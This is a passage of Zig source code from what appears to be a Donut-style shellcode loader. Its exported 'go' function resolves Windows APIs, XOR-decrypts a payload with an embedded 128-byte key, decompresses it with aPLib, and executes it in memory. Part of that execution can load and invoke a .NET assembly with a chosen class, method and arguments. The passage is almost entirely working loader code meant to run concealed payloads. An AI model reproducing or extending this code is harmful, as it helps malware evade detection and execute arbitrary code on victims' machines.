        } else if (!runAssembly(api, &ole, &sh, &ctx, typ, @ptrCast(&w_cls), @ptrCast(&w_method), w_args)) {
            freeAssembly(&ctx);
            rc = 7;
        } else {
            freeAssembly(&ctx);
        }
    }

    if (args_buf) |buf| {
        _ = api.VirtualFree.?(@ptrCast(buf), 0, MEM_RELEASE);
    }
    return rc;
}

/// Decrypt + decompress + run a zigdonut-style shellcode payload.
/// `data` points at `rlen` (the pop rcx/ecx already happened).
pub export fn go(data: [*c]u8) callconv(.C) u32 {
    var api: Api = .{};
    if (!getApi(&api)) return 1;

    const p: [*]const u8 = @ptrCast(data);
    const rlen: usize = rd32(p, 0);
    const packlen: usize = rd32(p, 4);
    if (rlen == 0 or packlen == 0) return 2;

    const key = p[8 .. 8 + 128];
    const src = p[137 .. 137 + packlen];
    dbg("go rlen={d} packlen={d} src={*}", .{ rlen, packlen, src.ptr });

    const enc = api.VirtualAlloc.?(0, packlen, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    dbg("go enc={*}", .{enc});
    if (enc == null) return 3;
    var i: usize = 0;
    while (i < packlen) : (i += 1) enc[i] = src[i] ^ key[i & 127];

    const out = api.VirtualAlloc.?(0, rlen, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    dbg("go out={*}", .{out});
    if (out == null) {
        _ = api.VirtualFree.?(enc, 0, MEM_RELEASE);
        return 3;
    }

    depack.aP_depack(@ptrCast(enc), @ptrCast(out));
    _ = api.VirtualFree.?(enc, 0, MEM_RELEASE);

    const rc = runBlob(&api, out[0..rlen]);
    _ = api.VirtualFree.?(out, 0, MEM_RELEASE);
    return rc;
}

pub export fn goEnd() void {}

/// Direct entry used by dotnetdebug.zig (blob already decompressed).
pub fn loadBlob(blob: []u8) u32 {
    var api: Api = .{};
    if (!getApi(&api)) return 1;
    return runBlob(&api, blob);
}
